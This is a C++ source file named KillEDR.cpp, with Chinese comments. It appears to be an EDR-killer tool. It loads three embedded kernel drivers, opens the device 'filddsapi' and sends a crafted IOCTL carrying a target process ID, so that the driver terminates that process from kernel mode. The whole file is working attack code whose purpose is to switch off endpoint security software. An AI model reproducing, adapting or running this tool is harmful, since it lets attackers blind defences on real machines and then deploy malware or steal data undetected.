// KillEDR.cpp : 此文件包含 "main" 函数。程序执行将在此处开始并结束。
//

#include <Windows.h>
#include <iostream>
#include <iomanip>

#include "LoadDriver.h"
#include "1.h"
#include "2.h"
#include "3.h"

using namespace std;

#define IOCTL_MY_CODE 0x80112053

#pragma pack(push,1)
struct EVENT_DATA {
    int PID;
    DWORD Field1;
    DWORD ExitStatus;
    DWORD Field3;
    DWORD Field4;
    DWORD Field5;
    DWORD Control;
};
#pragma pack(pop)

// helpers
void hex_dump(const void* p, size_t len, uint64_t baseAddr = 0) {
    const unsigned char* d = reinterpret_cast<const unsigned char*>(p);
    for (size_t i = 0; i < len; i += 16) {
        // 打印偏移地址
        std::cout << std::hex << std::setw(16) << std::setfill('0')
            << (baseAddr + i) << " : ";
        // 打印 16 字节数据
        for (size_t j = 0; j < 16 && i + j < len; ++j) {
            std::cout << std::uppercase << std::setw(2) << std::setfill('0')
                << static_cast<int>(d[i + j]) << " ";
        }
        std::cout << std::endl;
    }
    // 恢复输出流状态，避免影响后续输出
    std::cout << std::dec << std::setfill(' ');
}


int main(int argc, char** argv) {
    // 获取输入的进程id
    if (argc < 2) {
        std::cerr << "Usage: " << argv[0] << " <PID>" << std::endl;
        return 1;
    }

    // 加载驱动
    BOOLEAN bFilnk = R3_LoadDriverApi("filnk", sysdata_1, sizeof(sysdata_1));
    BOOLEAN bFilwfp = R3_LoadDriverApi("filwfp", sysdata_2, sizeof(sysdata_2));
    BOOLEAN bFildds = R3_LoadDriverApi("fildds", sysdata_3, sizeof(sysdata_3));
    if (!bFilnk && !bFilwfp && !bFildds)
    {
        std::cerr << "[-] Need Load Driver!!!" << std::endl;
        return 1;
    }

    // 将第二个参数解析为 int
    int pid = std::atoi(argv[1]);

    HANDLE hDevice = CreateFileW(
        L"\\\\.\\filddsapi",
        GENERIC_READ | GENERIC_WRITE,
        0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);

    if (hDevice == INVALID_HANDLE_VALUE) {
        std::cerr << "[-] Failed to open device. Error: " << GetLastError() << std::endl;
        return 1;
    }

    // 准备缓冲
    const SIZE_T eventSize = sizeof(EVENT_DATA);
    // 我们给 inbuf 足够大以便试验（也可改为 exact size）
    BYTE* inbuf = (BYTE*)VirtualAlloc(NULL, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!inbuf) { std::cerr << "alloc fail\n"; return 1; }
    ZeroMemory(inbuf, 0x1000);

    EVENT_DATA* e = (EVENT_DATA*)inbuf;

    // 填充 EVENT_DATA 的可识别字段（便于 WinDbg 搜索）
    e->PID = pid;   // 随机易识别值
    e->Field1 = 0x11111111;
    e->ExitStatus = 0;
    e->Field3 = 0x33333333;
    e->Field4 = 0x44444444;
    e->Field5 = 0x55555555;
    e->Control = IOCTL_MY_CODE;  // ioctl

    // 打印地址与内存（方便在内核端对比）
    std::cout << "[+] User inbuf addr : " << static_cast<void*>(inbuf)
        << " (size ~0x1000)" << std::endl;
    std::cout << "[+] EVENT_DATA addr : " << static_cast<void*>(e)
        << " (size " << eventSize << ")" << std::endl;
    std::cout << "\n--- inbuf hex dump (first 256 bytes) ---" << std::endl;
    hex_dump(inbuf, 256, (UINT64)(UINT_PTR)inbuf);

    // 发 IOCTL：输入采用 inbuf（大小可按需调整）
    BYTE outbuf[0x200] = { 0 };
    DWORD returned = 0;
    BOOL ok = DeviceIoControl(
        hDevice,
        IOCTL_MY_CODE,
        inbuf, (DWORD)0x100,      // 发送整个页（驱动会看大小）
        outbuf, sizeof(outbuf),
        &returned,
        nullptr);

    if (!ok) {
        std::cerr << "[-] DeviceIoControl failed. GetLastError=" << GetLastError() << std::endl;
    }
    else {
        std::cout << "[+] IOCTL success, returned = " << returned << " bytes\n";
        std::cout << "\n--- outbuf hex dump (first 256 bytes) ---" << std::endl;
        hex_dump(outbuf, min<DWORD>(returned, 256), 0);

        if (returned >= sizeof(DWORD)) {
            DWORD status = *(DWORD*)outbuf;
            std::cout << "[+] Driver returned NTSTATUS = 0x"
                << std::hex << status << std::endl;
            if (status == 0xC000000B) {
                std::cout << "[-] STATUS_INVALID_HANDLE (0xC000000B)\n";
            }
            else if (status == 0 && e->Control == IOCTL_MY_CODE)
            {
                std::cout << "[INFO] [ZwTerminateProcess] "
                    << "PID=" << std::dec << e->PID
                    << " => Success" << std::endl;
            }
        }
    }

    // 清理
    VirtualFree(inbuf, 0, MEM_RELEASE);
    CloseHandle(hDevice);
    //system("pause");
    return 0;
}
